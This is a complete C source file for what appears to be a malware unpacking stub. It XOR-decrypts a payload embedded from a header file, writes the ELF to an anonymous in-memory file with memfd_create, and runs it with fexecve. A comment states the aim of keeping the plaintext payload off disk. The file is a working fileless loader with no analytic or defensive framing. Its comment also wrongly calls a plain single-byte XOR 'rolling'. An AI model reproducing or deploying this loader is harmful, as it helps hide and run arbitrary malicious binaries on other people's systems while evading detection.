#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/syscall.h>
#include "packed_data.h"

// Decryption routine: single-byte rolling XOR
static void decrypt_payload(unsigned char *data, unsigned int len, unsigned char key) {
    for (unsigned int i = 0; i < len; i++) {
        data[i] ^= key;
    }
}

int main(int argc, char *argv[]) {
    printf("[*] Initializing unpacking stub...\n");
    printf("[*] Target payload size: %u bytes\n", PAYLOAD_LEN);

    decrypt_payload(encrypted_payload, PAYLOAD_LEN, xor_key);
    printf("[+] Payload successfully reconstructed in memory.\n");

    // Write decrypted ELF to an anonymous in-memory file and execute it directly,
    // so the plaintext payload never touches disk.
    int fd = syscall(SYS_memfd_create, "unpacked", 0);
    if (fd < 0) { perror("memfd_create"); return 1; }
    write(fd, encrypted_payload, PAYLOAD_LEN);

    char *const child_argv[] = { "unpacked", NULL };
    fflush(stdout);
    fexecve(fd, child_argv, environ);
    perror("fexecve failed");
    return 1;
}
